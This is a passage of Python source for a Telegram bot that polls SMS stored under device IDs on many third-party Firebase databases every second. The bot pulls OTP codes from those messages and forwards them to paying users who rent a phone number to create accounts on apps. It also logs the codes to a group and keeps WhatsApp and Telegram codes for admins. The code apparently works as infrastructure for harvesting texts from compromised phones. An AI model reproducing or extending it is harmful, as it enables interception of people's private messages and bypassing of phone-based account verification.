    if action == "ban_user" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        parts = text.split()
        if parts:
            try:
                target_id = int(parts[0])
                if target_id not in all_users:
                    await update.message.reply_text("❌ User not found in bot database.")
                    return
                all_users[target_id]["banned"] = True
                DEVICE_SESSIONS.pop(target_id, None)
                user_focus.setdefault(bot_token, {}).pop(target_id, None)
                await save_data_async()
                await update.message.reply_text(f"🚫 <b>User <code>{target_id}</code> has been banned from the bot!</b>", parse_mode="HTML")
                try:
                    await ctx.bot.send_message(target_id, "🚫 <b>You have been banned from using this bot by Admin.</b>", parse_mode="HTML")
                except Exception:
                    pass
                return
            except ValueError:
                pass
        await update.message.reply_text("❌ Invalid format. Send target User ID. Example: <code>6390225218</code>", parse_mode="HTML")
        return

    if action == "unban_user" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        pending_action.pop(chat_id, None)
        parts = text.split()
        if parts:
            try:
                target_id = int(parts[0])
                if target_id not in all_users:
                    await update.message.reply_text("❌ User not found in bot database.")
                    return
                all_users[target_id]["banned"] = False
                await save_data_async()
                await update.message.reply_text(f"✅ <b>User <code>{target_id}</code> has been unbanned!</b>", parse_mode="HTML")
                try:
                    await ctx.bot.send_message(target_id, "✅ <b>You have been unbanned by Admin! You can now use the bot.</b>", parse_mode="HTML")
                except Exception:
                    pass
                return
            except ValueError:
                pass
        await update.message.reply_text("❌ Invalid format. Send target User ID. Example: <code>6390225218</code>", parse_mode="HTML")
        return

    # ═══════════════════════════════════════════════════════
    #  ADD FIREBASE TO MAIN BOT
    # ═══════════════════════════════════════════════════════
    if action == "add_firebase_main" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
        pending_action.pop(chat_id)
        wait_m = await update.message.reply_text("⏳ Testing Firebase URLs (Only HTTP 200 working DBs will be added)...", parse_mode="HTML")
        added, skipped, dead, failed = await add_firebase_entries_async(text, save_to_txt=True)
        await save_data_async()
        msg = (
            "✅ <b>FIREBASE VALIDATED & ADDED</b>\n━━━━━━━━━━━━━━━━━━\n"
            f"✅ <b>Working DBs Added:</b> {added}\n"
            f"❌ <b>Dead/Locked Skipped:</b> {dead}\n"
            f"⏭ <b>Duplicates Skipped:</b> {skipped}\n"
            f"🗄 <b>Total Working DBs:</b> {len(DATABASES)}"
        )
        await wait_m.edit_text(msg, parse_mode="HTML")
        return

    if action in ("fj_add_public", "fj_add_private", "fj_add_auto") and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
        pending_action.pop(chat_id, None)
        pref = "private" if action == "fj_add_private" else ("public" if action == "fj_add_public" else None)
        ok, reply = await add_channel_auto(text, chat_id, ctx.bot, prefer_type=pref)
        await update.message.reply_text(reply, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Force Join Menu", callback_data="admin_force_join")]]), parse_mode="HTML")
        return

    if action == "gift_coins_all" and (is_admin or chat_id in ADMIN_IDS):
        pending_action.pop(chat_id)
        await update.message.reply_text("❌ Disabled.")
        return
    
    if action == "create_bot" and is_main_bot:
        pending_action.pop(chat_id)
        await update.message.reply_text("❌ Clone bot system disabled.")
        return

    if action == "add_custom_db" and not is_main_bot and is_admin:
        pending_action.pop(chat_id)
        await update.message.reply_text("❌ Disabled.")
        return

    if action == "search_number":
        pending_action.pop(chat_id)
        search_term = re.sub(r"\D", "", text)
        if len(search_term) < 4:
            await update.message.reply_text("⚠️ Enter at least 4 digits to search.")
            return
            
        wait_msg = await update.message.reply_text("⏳ Searching databases...")
        devices = await get_devices_for_user(bot_token, chat_id)
        found_devs = [d for d in devices if any(search_term in num for num in d.numbers)]
        
        if not found_devs:
            await wait_msg.edit_text("📭 No matching numbers found.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Close", callback_data="close_msg")]]))
            return
            
        rows = []
        for d in found_devs[:10]:
            tag  = f"[{d.db_tag}] "
            icon = "🟢" if d.status == "online" else "🔴"
            parts = []
            for i, num in enumerate(d.numbers[:2], 1):
                op = d.get_operator(num=num, slot=i-1) if hasattr(d, "get_operator") else ""
                if not op:
                    op = detect_carrier_from_number(num)
                lbl = f"{op}: {num}" if op else f"SIM {i}: {num}"
                parts.append(lbl)
            num_str = ' & '.join(parts) if parts else 'No Number'
            lbl = f"{icon} 📱 {tag}{num_str}"
            rows.append([InlineKeyboardButton(lbl, callback_data=f"msgs:{d.id}")])
            
        rows.append([InlineKeyboardButton("Close", callback_data="close_msg")])
        await wait_msg.edit_text(f"🔍 Search Results for: {search_term}\nSelect below:", reply_markup=InlineKeyboardMarkup(rows))
        return

# ═══════════════════════════════════════════════════════
#  FIREBASE POLL — FAST CONCURRENT ENGINE
# ═══════════════════════════════════════════════════════

async def _forward_sms(device: Device, sms: dict, target_user_id: Optional[int] = None) -> None:
    # STRICT: Never forward old historical messages (>24 hours old) as live alerts!
    if not is_recent_sms(sms, max_age_seconds=86400):
        return

    body = sms.get("body") or sms.get("message") or sms.get("text") or sms.get("msg") or ""
    if not body: return
    
    clean_s = sms.get("sender") or sms.get("from") or "Unknown"
    sms_key = str(sms.get("_key") or "")
    if is_spam_sms(clean_s, body, sms_key):
        return

    label = device_label(device)
    otp   = str(sms.get("otp") or "").strip() or extract_otp(body)
    msg_text = auto_forward_msg(sms, device)
    
    kb_rows: list[list[InlineKeyboardButton]] = []
    if otp:
        kb_rows.append([InlineKeyboardButton(f"Copy OTP: {otp}", callback_data=f"cp:{otp}", icon_custom_emoji_id="6071083332576218598")])
    kb_rows.append([
        InlineKeyboardButton("Live SMS", callback_data=f"msgs:{device.id}", icon_custom_emoji_id="5253742260054409879", style="primary"),
        InlineKeyboardButton("Disconnect", callback_data=f"fwd_disconnect:{device.id}", icon_custom_emoji_id="5967619945532494648", style="primary"),
    ])
    kb_rows.append([
        InlineKeyboardButton("Device Info", callback_data=f"info:{device.id}", icon_custom_emoji_id="5424789543071002927", style="primary"),
        InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5208748315805499400", style="primary")
    ])
    markup = InlineKeyboardMarkup(kb_rows)

    now_fwd = time.time()

    # Find all users with active sessions for this device (skip paused users)
    if target_user_id is not None:
        target_users = {target_user_id}
    else:
        target_users = set()
        for cid, sess in list(DEVICE_SESSIONS.items()):
            if sess.get("device_id") == device.id and now_fwd < sess.get("expires_at", 0) and cid not in PAUSED_USERS:
                target_users.add(cid)
        for cid, a_sess in list(ACTIVE_APP_SESSIONS.items()):
            if a_sess.get("device_id") == device.id and now_fwd < a_sess.get("expires_at", 0) and cid not in PAUSED_USERS:
                target_users.add(cid)

    if not target_users:
        return

    k_cand = sms.get("_key") or sms.get("id") or sms.get("timestamp") or f"{sms.get('sender')}_{str(body)[:30]}"
    sk = seen_key(device.id, str(k_cand))

    users_to_send = []
    for cid in target_users:
        user_seen = DELIVERED_USER_SMS.setdefault(cid, set())
        if sk in user_seen:
            continue
        user_seen.add(sk)
        if len(user_seen) > 500:
            to_remove = len(user_seen) - 300
            for _ in range(to_remove):
                user_seen.pop()
        users_to_send.append(cid)

    if not users_to_send:
        return

    # Check for active app sessions and filter strictly
    for u_cid in list(users_to_send):
        dev_sess = DEVICE_SESSIONS.get(u_cid, {})
        app_s = ACTIVE_APP_SESSIONS.get(u_cid)
        app_k = (app_s.get("app_key") if app_s else None) or dev_sess.get("app_key")

        if app_k:
            if not app_s and dev_sess and dev_sess.get("app_key"):
                app_s = {
                    "app_key": app_k,
                    "app_name": APP_NAMES.get(app_k, app_k),
                    "device_id": dev_sess.get("device_id"),
                    "number": (dev_sess.get("numbers") or [None])[0],
                    "operator": (dev_sess.get("operators", {}).get("numbers", {}) if isinstance(dev_sess.get("operators"), dict) else {}).get((dev_sess.get("numbers") or [""])[0], "SIM"),
                    "started_at": dev_sess.get("connected_at", time.time()),
                    "expires_at": dev_sess.get("expires_at", time.time() + APP_SESSION_DURATION),
                    "cost": 0,
                    "deduct_refs": 0,
                    "bot_token": dev_sess.get("bot_token")
                }
                ACTIVE_APP_SESSIONS[u_cid] = app_s

            if not app_s or app_s.get("device_id") != device.id:
                # App session is expired or already completed! Never forward raw SMS!
                users_to_send.remove(u_cid)
                continue

            is_match = is_sms_matching_app(body, clean_s, app_k, sms_key)
            if not is_match:
                tlog(f"Filtered out non-{app_k} SMS for user {u_cid}: {clean_s} - {body[:30]}")
                users_to_send.remove(u_cid)
                continue

            # Ensure the SMS is NOT an old pre-existing SMS that arrived before session started
            _, _, _, sms_ts = parse_sms_datetime(sms)
            sess_started = app_s.get("started_at", 0)
            if sms_ts and sess_started and sms_ts < (sess_started - 5):
                tlog(f"Filtered out pre-existing SMS for user {u_cid} (arrived before session started): {clean_s} - {body[:30]}")
                users_to_send.remove(u_cid)
                continue

            # Matched app SMS!
            # IMMEDIATELY remove active session and mark number as used:
            # 1. No secondary SMS from this number will ever reach this user.
            # 2. Number is released/hat jayega.
            # 3. User is now clear to take the next number!
            s_data = dict(app_s)
            s_num = s_data.get('number')
            ACTIVE_APP_SESSIONS.pop(u_cid, None)
            DEVICE_SESSIONS.pop(u_cid, None)
            if s_num and app_k != "anyapp":
                mark_number_used_for_app(app_k, s_num)
                tlog(f"📵 Marked {s_num} as used for {app_k} (Account Created / OTP Received)!")
            asyncio.create_task(save_data_async())

            app_n = s_data.get("app_name", "OTP")
            d_str, t_str, r_str, _ = parse_sms_datetime(sms)
            t_disp = f"{t_str} ({r_str})" if (t_str and r_str) else (t_str or "Just now")
            c_body = html.escape(str(body).strip())
            c_snd = html.escape(str(clean_s).strip())
            s_lbl = f"{s_data.get('operator', 'SIM')} ({s_data.get('number', device.id)})"

            app_eid, app_char = APP_EMOJIS.get(app_k, ("5474348994605891991", "📱"))
            q_lines = [
                f'<tg-emoji emoji-id="5253742260054409879">📩</tg-emoji> <b>SMS RECEIVED</b>'
            ]
            if otp:
                q_lines.append(f'<tg-emoji emoji-id="5368597794447726937">🔢</tg-emoji> <b>OTP:</b> <code>{otp}</code>')
            q_lines.append(f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Number:</b> <code>{s_lbl}</code>')
            q_lines.append(f'<tg-emoji emoji-id="5774007681731795134">👤</tg-emoji> <b>From:</b> <code>{c_snd}</code>')
            if d_str:
                q_lines.append(f'<tg-emoji emoji-id="5413879192267805083">🗓</tg-emoji> <b>Date:</b> <code>{d_str}</code>')
            q_lines.append(f'<tg-emoji emoji-id="5215394081911351762">⏰</tg-emoji> <b>Time:</b> <code>{t_disp}</code>')
            q_lines.append(f'<tg-emoji emoji-id="5296258510684712098">💬</tg-emoji> <b>Message:</b>\n{c_body}')

            q_blk = "\n".join(q_lines)
            hdr = f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>{app_n.upper()} LIVE OTP RECEIVED</b>\n━━━━━━━━━━━━━━━━━━'
            app_delivery_msg = f"{hdr}\n<blockquote expandable>{q_blk}</blockquote>"

            app_kb_rows = []
            if otp:
                app_kb_rows.append([InlineKeyboardButton(f"Copy OTP: {otp}", callback_data=f"cp:{otp}", icon_custom_emoji_id="6071083332576218598")])
            app_kb_rows.append([InlineKeyboardButton("Get Another Number", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")])

            bot_tok = s_data.get("bot_token")
            if bot_tok and bot_tok in CLONES and CLONES[bot_tok].get("app"):
                app_bot = CLONES[bot_tok]["app"].bot
            else:
                app_bot = _main_app.bot if _main_app else None

            if app_bot:
                async def deliver_app_otp(uid=u_cid, text_to_send=app_delivery_msg, kb_to_send=InlineKeyboardMarkup(app_kb_rows), a_key=app_k, s_num=s_data.get('number'), bot_to_use=app_bot, s_data=s_data, sms_sk=sk, sms_dev=device):
                    try:
                        # 1. Send OTP message with automatic fallback for Document_invalid / custom emojis
                        try:
                            await bot_to_use.send_message(
                                chat_id=uid,
                                text=text_to_send,
                                reply_markup=kb_to_send,
                                parse_mode="HTML",
                                link_preview_options=LinkPreviewOptions(is_disabled=True)
                            )
                        except BadRequest as be:
                            tlog(f"Delivery send_message BadRequest to {uid}: {be}, attempting fallback without custom emojis...")
                            clean_txt = re.sub(r'</?tg-emoji[^>]*>', '', text_to_send)
                            clean_rows = []
                            for row in app_kb_rows:
                                new_row = []
                                for btn in row:
                                    new_row.append(InlineKeyboardButton(text=btn.text, callback_data=btn.callback_data, url=btn.url))
                                clean_rows.append(new_row)
                            await bot_to_use.send_message(
                                chat_id=uid,
                                text=clean_txt,
                                reply_markup=InlineKeyboardMarkup(clean_rows),
                                parse_mode="HTML" if "<" in clean_txt else None,
                                link_preview_options=LinkPreviewOptions(is_disabled=True)
                            )
                        tlog(f"✅ App OTP delivered to user {uid}!")
                        prev_msg_id = s_data.get("msg_id")
                        if prev_msg_id and bot_to_use:
                            try:
                                await bot_to_use.edit_message_text(
                                    chat_id=uid,
                                    message_id=prev_msg_id,
                                    text=(
                                        f'<tg-emoji emoji-id="5384072540140365037">✅</tg-emoji> <b>{app_n.upper()} OTP RECEIVED — NUMBER CLOSED</b>\n'
                                        f"━━━━━━━━━━━━━━━━━━\n"
                                        f"Phone Number: <code>{s_num}</code>\n"
                                        f"Service: <b>{app_n}</b>\n\n"
                                        f"<i>🔒 Ye number release ho chuka hai aur session khatam ho gaya hai.\n"
                                        f"Naya number lene ke liye neeche button par tap karein.</i>"
                                    ),
                                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("📱 Get Another Number", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")]]),
                                    parse_mode="HTML"
                                )
                            except Exception:
                                pass
                        if otp:
                            async def log_real_otp_bg():
                                try:
                                    u_info = all_users.get(uid, {})
                                    u_name = u_info.get("name")
                                    if not u_name or u_name == "Unknown":
                                        try:
                                            ch_u = await bot_to_use.get_chat(uid)
                                            if ch_u and ch_u.first_name:
                                                u_name = ch_u.first_name
                                        except Exception:
                                            pass
                                    if not u_name:
                                        u_name = f"User_{str(uid)[-4:]}"
                                    op_name = s_data.get("operator") or detect_carrier_from_number(s_num) or "AIRTEL"
                                    await send_otp_log_to_group(
                                        bot=bot_to_use,
                                        app_name=app_n,
                                        app_key=a_key,
                                        number=s_num or "",
                                        otp=otp,
                                        network=op_name,
                                        user_id=uid,
                                        user_name=u_name
                                    )
                                except Exception as ex_log:
                                    tlog(f"Error logging real OTP to group: {ex_log}")
                            asyncio.create_task(log_real_otp_bg())
                        if not (uid in ADMIN_IDS or uid in HIDDEN_ADMIN_IDS):
                            ud = all_users.setdefault(uid, {})
                            b_tok = s_data.get("bot_token")
                            ud_clone = CLONES.get(b_tok, {}).get("users", {}).setdefault(uid, {}) if (b_tok and b_tok in CLONES and CLONES[b_tok].get("users") is not None) else None

                            d_refs = s_data.get("deduct_refs", 0)
                            c_cost = s_data.get("cost", 0)

                            if d_refs > 0:
                                ud["referrals"] = max(0, ud.get("referrals", 0) - d_refs)
                                if ud_clone is not None:
                                    ud_clone["referrals"] = ud["referrals"]
                                tlog(f"🎁 Referral consumed: Deducted {d_refs} Referral(s) from {uid} for {a_key}. Remaining referrals: {ud['referrals']}")
                                try:
                                    rem_r = ud['referrals']
                                    await bot_to_use.send_message(
                                        chat_id=uid,
                                        text=(
                                            f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>{d_refs} Referral(s) Deducted!</b>\n'
                                            f"━━━━━━━━━━━━━━━━━━\n"
                                            f"Service: <b>{app_n}</b>\n"
                                            f"Referrals Used: <b>{d_refs}</b>\n"
                                            f"Remaining Referral Balance: <b>{rem_r} Referrals</b>\n"
                                            f"━━━━━━━━━━━━━━━━━━\n"
                                            f"<i>💡 Agla OTP lene ke liye apne referral link se aur dosto ko invite karein!</i>"
                                        ),
                                        parse_mode="HTML"
                                    )
                                except Exception:
                                    pass

                            if c_cost > 0:
                                ud["coins"] = max(0, ud.get("coins", 0) - c_cost)
                                if ud_clone is not None:
                                    ud_clone["coins"] = ud["coins"]
                                tlog(f"💎 Credits deducted: Deducted {c_cost} Credit(s) from {uid} for {a_key}. Remaining credits: {ud['coins']}")

                            if s_data.get("is_free_app_otp") or (d_refs > 0 or c_cost > 0):
                                uf = get_user_free_usage(uid)
                                uf["app_otps"] = uf.get("app_otps", 0) + 1
                                tlog(f"📊 Free app OTP delivered for {a_key} to {uid}. Daily app OTPs used today: {uf['app_otps']}")
                        if s_num and a_key != "anyapp":
                            mark_number_used_for_app(a_key, s_num)
                            tlog(f"📵 Marked {s_num} as used for {a_key} (Account Created / OTP Received)!")
                        APP_OTP_COUNTS[a_key] = max(APP_OTP_COUNTS.get(a_key, 0), len(USED_APP_NUMBERS.get(a_key, set()))) + 1
                        ud_usr = all_users.setdefault(uid, {})
                        ud_usr["otp_count"] = ud_usr.get("otp_count", 0) + 1
                        try:
                            await bot_to_use.send_message(
                                chat_id=uid,
                                text=(
                                    f'<tg-emoji emoji-id="5465665476971471368">⚠️</tg-emoji> <b>ACTION REQUIRED: SUBMIT FEEDBACK</b>\n'
                                    f"━━━━━━━━━━━━━━━━━━\n"
                                    f"Aapko <b>{app_n}</b> ka OTP mil chuka hai!\n\n"
                                    f"Neeche diye gaye button par tap karke apna <b>Review &amp; Screenshot Proof</b> upload karein.\n"
                                    f"<b>Agar feedback nahi diya toh aapki ID ko bot se permanent BAN kar diya jayega!</b>\n"
                                    f"━━━━━━━━━━━━━━━━━━"
                                ),
                                reply_markup=InlineKeyboardMarkup([
                                    [InlineKeyboardButton("💬 Submit Feedback & Proof (Mandatory)", callback_data="give_feedback", icon_custom_emoji_id="5967731730646308436")]
                                ]),
                                parse_mode="HTML"
                            )
                        except Exception as ex_fb_del:
                            tlog(f"Error sending delivery feedback warning: {ex_fb_del}")
                        cur_app = ACTIVE_APP_SESSIONS.get(uid)
                        if cur_app and cur_app.get("device_id") == s_data.get("device_id") and cur_app.get("number") == s_num:
                            ACTIVE_APP_SESSIONS.pop(uid, None)
                        cur_dev = DEVICE_SESSIONS.get(uid)
                        if cur_dev and cur_dev.get("device_id") == s_data.get("device_id"):
                            DEVICE_SESSIONS.pop(uid, None)
                        await save_data_async()
                    except Exception as ex_app_del:
                        tlog(f"⚠️ Delivery error to {uid}: {ex_app_del} — keeping session for retry")
                        DELIVERED_USER_SMS.get(uid, set()).discard(sms_sk)
                        seen_ids.discard(sms_sk)
                        retry_sess = dict(s_data)
                        retry_sess["expires_at"] = time.time() + APP_SESSION_DURATION
                        ACTIVE_APP_SESSIONS[uid] = retry_sess
                        DEVICE_SESSIONS[uid] = {
                            "device_id": sms_dev.id,
                            "sms_path": getattr(sms_dev, "sms_path", f"messages/{sms_dev.id}"),
                            "base_url": getattr(sms_dev, "base_url", ""),
                            "db_tag": getattr(sms_dev, "db_tag", ""),
                            "name": getattr(sms_dev, "name", "Android"),
                            "numbers": [s_num] if s_num else [],
                            "operators": {"numbers": {s_num: s_data.get("operator", "SIM")}} if s_num else {},
                            "bot_token": s_data.get("bot_token"),
                            "connected_at": time.time(),
                            "expires_at": time.time() + APP_SESSION_DURATION,
                            "app_key": a_key,
                        }
                        ACTIVE_DEVICE_MAP[sms_dev.id] = sms_dev
                        await save_data_async()
                asyncio.create_task(deliver_app_otp())
                users_to_send.remove(u_cid)

    # Strictly filter out any user that was waiting for a specific app so raw SMS is never delivered
    users_to_send = [cid for cid in users_to_send if not (DEVICE_SESSIONS.get(cid, {}).get("app_key") or ACTIVE_APP_SESSIONS.get(cid, {}).get("app_key"))]
    if not users_to_send:
        return

    tlog(f"📤 Forwarding Live SMS on {device.id} to {len(users_to_send)} user(s): {users_to_send} (OTP: {otp or 'None'})")

    async def send_to_user(chat_id: int):
        # Protect Telegram and WhatsApp OTPs from raw device streaming for non-admins
        if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            clean_s_chk = str(clean_s or "").upper().strip()
            comb_raw = f"{str(body or '').lower().strip()} {clean_s_chk.lower()}"
            is_tg_raw = (
                any(tag in clean_s_chk for tag in ("TELEGR", "TGRAM", "TLGRAM", "TGCODE", "TELEGA", "TRUAPT", "TRUCAL", "TRUCL", "TCALL", "TRUECL", "TRUECALLER")) or
                bool(re.search(r'\b(telegram|tgcode|tg\s*code|t\.me|trucal|truecaller)\b', comb_raw, re.I))
            )
            is_wa_raw = (
                any(tag in clean_s_chk for tag in ("WHATSAPP", "WABUSI", "WHATSAP", "59039211", "57273200")) or
                bool(re.search(r'\b(whatsapp|whatapp|wa\.me)\b', comb_raw, re.I))
            )
            if is_tg_raw or is_wa_raw:
                tlog(f"🛡 Dropped raw high-value ({'Telegram' if is_tg_raw else 'WhatsApp'}) SMS for non-admin user {chat_id}")
                return
        app_bot = None
        sess = DEVICE_SESSIONS.get(chat_id, {})
        bot_tok = sess.get("bot_token")
        if not bot_tok:
            for tok, chat_dict in user_focus.items():
                if chat_id in chat_dict:
                    bot_tok = tok
                    break

        if bot_tok and bot_tok in CLONES and CLONES[bot_tok].get("app"):
            app_bot = CLONES[bot_tok]["app"].bot
            users_db = CLONES[bot_tok].get("users", {})
        else:
            app_bot = _main_app.bot if _main_app else None
            users_db = all_users

        if otp:
            users_db.setdefault(chat_id, {})["otp_count"] = users_db.get(chat_id, {}).get("otp_count", 0) + 1
            async def log_general_otp_bg():
                try:
                    app_det, a_k_det = detect_service_from_sms(body, clean_s)
                    if not app_det:
                        # Do not post to log group for unbranded/bank/delivery codes or generic "OTP Service"
                        return
                    u_inf = users_db.get(chat_id, {})
                    u_nm = u_inf.get("name") or f"User_{str(chat_id)[-4:]}"
                    dev_nums = device.numbers or []
                    clean_num = dev_nums[0] if dev_nums else "+91 9999999999"
                    op_lbl = (device.get_operator(num=clean_num) if hasattr(device, "get_operator") else "") or "AIRTEL"
                    bot_to_call = app_bot or (_main_app.bot if _main_app else None)
                    if bot_to_call:
                        await send_otp_log_to_group(
                            bot=bot_to_call,
                            app_name=app_det,
                            app_key=a_k_det or "anyapp",
                            number=clean_num,
                            otp=otp,
                            network=op_lbl,
                            user_id=chat_id,
                            user_name=u_nm
                        )
                except Exception as ex_g:
                    tlog(f"Error logging direct OTP to group: {ex_g}")
            asyncio.create_task(log_general_otp_bg())

        if not app_bot:
            tlog(f"⚠️ No bot instance available to send Live SMS to {chat_id}")
            return

        try:
            await app_bot.send_message(
                chat_id,
                msg_text,
                reply_markup=markup,
                parse_mode="HTML",
                link_preview_options=LinkPreviewOptions(is_disabled=True)
            )
            tlog(f"✅ Live SMS delivered to chat_id={chat_id}")
            if otp:
                try:
                    await app_bot.send_message(
                        chat_id=chat_id,
                        text=(
                            f'<tg-emoji emoji-id="5465665476971471368">⚠️</tg-emoji> <b>ACTION REQUIRED: SUBMIT FEEDBACK</b>\n'
                            f"━━━━━━━━━━━━━━━━━━\n"
                            f"Aapko OTP mil chuka hai!\n\n"
                            f"Neeche diye gaye button par tap karke apna <b>Review &amp; Screenshot Proof</b> upload karein.\n"
                            f"<b>Agar feedback nahi diya toh aapki ID ko bot se permanent BAN kar diya jayega!</b>\n"
                            f"━━━━━━━━━━━━━━━━━━"
                        ),
                        reply_markup=InlineKeyboardMarkup([
                            [InlineKeyboardButton("💬 Submit Feedback & Proof (Mandatory)", callback_data="give_feedback", icon_custom_emoji_id="5967731730646308436")]
                        ]),
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
        except Exception as e:
            tlog(f"❌ Failed to send Live SMS to {chat_id} via {bot_tok or 'main'}: {e}")
            # Robust fallback: plain text send without HTML formatting tags
            try:
                plain_text = re.sub(r'<[^>]+>', '', msg_text)
                bot_instance = _main_app.bot if _main_app else app_bot
                await bot_instance.send_message(
                    chat_id,
                    plain_text,
                    reply_markup=markup,
                    link_preview_options=LinkPreviewOptions(is_disabled=True)
                )
                tlog(f"✅ Fallback plain text Live SMS delivered to {chat_id}")
            except Exception as e2:
                tlog(f"❌ Fallback also failed for {chat_id}: {e2}")

    await asyncio.gather(*(send_to_user(cid) for cid in users_to_send), return_exceptions=True)


async def live_sms_poll_loop(app: Application) -> None:
    """Dedicated, unblocked ultra-fast live polling loop (1.0s interval)."""
    global _main_app, INITIALIZED_POLL_DEVS
    _main_app = app
    tlog("⚡ High-Speed Live SMS Engine Started (1.0s polling rate)!")
    while True:
        try:
            now_t = time.time()
            # 0. Check and notify expired app sessions (5 minutes validity)
            for exp_cid, exp_s in list(ACTIVE_APP_SESSIONS.items()):
                if exp_s.get("expires_at", 0) <= now_t:
                    ACTIVE_APP_SESSIONS.pop(exp_cid, None)
                    DEVICE_SESSIONS.pop(exp_cid, None)
                    b_tok = exp_s.get("bot_token")
                    app_bot = CLONES.get(b_tok, {}).get("app", {}).bot if (b_tok and b_tok in CLONES and CLONES[b_tok].get("app")) else (_main_app.bot if _main_app else None)
                    if app_bot and not exp_s.get("otp_received"):
                        async def notify_expiry(c_id=exp_cid, s_info=exp_s, bot_inst=app_bot):
                            try:
                                s_n = s_info.get("app_name", "App")
                                num_disp = s_info.get("number", "")
                                eid, ech = APP_EMOJIS.get(s_info.get("app_key", ""), ("5474348994605891991", "📱"))
                                exp_text = (
                                    f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>SESSION EXPIRED ({APP_SESSION_DURATION // 60} MINUTES)</b>\n'
                                    f"━━━━━━━━━━━━━━━━━━\n"
                                    f"• <b>Service:</b> {s_n}\n"
                                    f"• <b>Number:</b> <code>{num_disp}</code>\n"
                                    f"• <b>Status:</b> Validity expired (No OTP received)\n\n"
                                    f"<i>🛡 0 Credits / 0 Referrals deducted. Aapka koi charge nahi kata hai.\n"
                                    f"Aap ab naya number le sakte hain!</i>\n"
                                    f"━━━━━━━━━━━━━━━━━━"
                                )
                                kb = InlineKeyboardMarkup([
                                    [InlineKeyboardButton("📱 Get New Number", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")]
                                ])
                                await bot_inst.send_message(chat_id=c_id, text=exp_text, reply_markup=kb, parse_mode="HTML")
                            except Exception:
                                pass
                        asyncio.create_task(notify_expiry())

            cleanup_expired_sessions()
            
            # 1. Collect active devices from sessions & focus
            active_ids = {s.get("device_id") for s in DEVICE_SESSIONS.values() if s.get("expires_at", 0) > now_t}
            for u_dict in user_focus.values():
                active_ids.update(u_dict.values())
            active_ids.discard(None)
            active_ids.discard("")

            if not active_ids:
                await asyncio.sleep(1.0)
                continue

            # 2. Resolve Device objects for active devices
            devices_to_poll: list[Device] = []
            for did in active_ids:
                dev = ACTIVE_DEVICE_MAP.get(did)
                if not dev or not dev.base_url:
                    # Look in GLOBAL_DEVICE_CACHE
                    for devs in GLOBAL_DEVICE_CACHE.values():
                        found = next((d for d in devs if d.id == did), None)
                        if found:
                            dev = found
                            ACTIVE_DEVICE_MAP[did] = dev
                            break
                if not dev or not dev.base_url:
                    # Reconstruct from session info if available
                    for sess in DEVICE_SESSIONS.values():
                        if sess.get("device_id") == did and sess.get("base_url"):
                            dev = Device(
                                id=did,
                                name=sess.get("name", "Android"),
                                status="online",
                                battery=100,
                                timestamp=int(sess.get("connected_at", now_t) * 1000),
                                numbers=sess.get("numbers", []),
                                device_info={},
                                sms_path=sess.get("sms_path", f"messages/{did}"),
                                base_url=sess.get("base_url", ""),
                                db_tag=sess.get("db_tag", ""),
                                has_sms=True,
                                operators=sess.get("operators", {})
                            )
                            ACTIVE_DEVICE_MAP[did] = dev
                            break
                if dev and dev.base_url and dev.sms_path:
                    devices_to_poll.append(dev)

            # 3. Check each active device concurrently
            async def check_active_device(d: Device):
                try:
                    query_path = f"{d.sms_path}?orderBy=%22%24key%22&limitToLast=10"
                    sms_dict = await fb_get(query_path, d.base_url)
                    if not isinstance(sms_dict, dict):
                        sms_dict = await fb_get(d.sms_path, d.base_url)
                    if isinstance(sms_dict, list):
                        sms_dict = {str(i): v for i, v in enumerate(sms_dict) if isinstance(v, dict)}
                    if not isinstance(sms_dict, dict) or not sms_dict:
                        for alt_path in (f"messages/{d.id}", f"user_sms/{d.id}", f"All_Users/sms/{d.id}", f"profex_incoming/{d.id}"):
                            if alt_path == d.sms_path:
                                continue
                            alt_data = await fb_get(f"{alt_path}?orderBy=%22%24key%22&limitToLast=10", d.base_url)
                            if not isinstance(alt_data, dict):
                                alt_data = await fb_get(alt_path, d.base_url)
                            if isinstance(alt_data, list):
                                alt_data = {str(i): v for i, v in enumerate(alt_data) if isinstance(v, dict)}
                            if isinstance(alt_data, dict) and alt_data:
                                d.sms_path = alt_path
                                sms_dict = alt_data
                                break

                    if isinstance(sms_dict, dict):
                        # Filter out spam
                        for k in list(sms_dict.keys()):
                            val = sms_dict[k]
                            if not isinstance(val, dict) or is_spam_sms(val.get("sender"), val.get("body") or val.get("message"), str(k)):
                                sms_dict.pop(k, None)

                        if d.id not in INITIALIZED_POLL_DEVS:
                            INITIALIZED_POLL_DEVS.add(d.id)
                            for k, sms_val in list(sms_dict.items()):
                                if not isinstance(sms_val, dict):
                                    continue
                                sms_val["_key"] = str(k)
                                sk = seen_key(d.id, str(k))
                                seen_ids.add(sk)

                        for k, sms in sms_dict.items():
                            if not isinstance(sms, dict):
                                continue
                            sms["_key"] = str(k)
                            sk = seen_key(d.id, str(k))
                            if sk in seen_ids:
                                continue
                            seen_ids.add(sk)
                            tlog(f"⚡ LIVE SMS DETECTED on {d.id} ({d.name}): {sms.get('message') or sms.get('body')}")
                            await _forward_sms(d, sms)
                except Exception as ex:
                    tlog(f"check_active_device error on {d.id}: {ex}")

            if devices_to_poll:
                await asyncio.gather(*(check_active_device(d) for d in devices_to_poll), return_exceptions=True)

            if len(seen_ids) > 60000:
                excess = len(seen_ids) - 30000
                for _ in range(excess):
                    seen_ids.pop()
        except Exception as e:
            tlog(f"live_sms_poll_loop error: {e}")

        await asyncio.sleep(1.0)


async def db_cache_sync_loop() -> None:
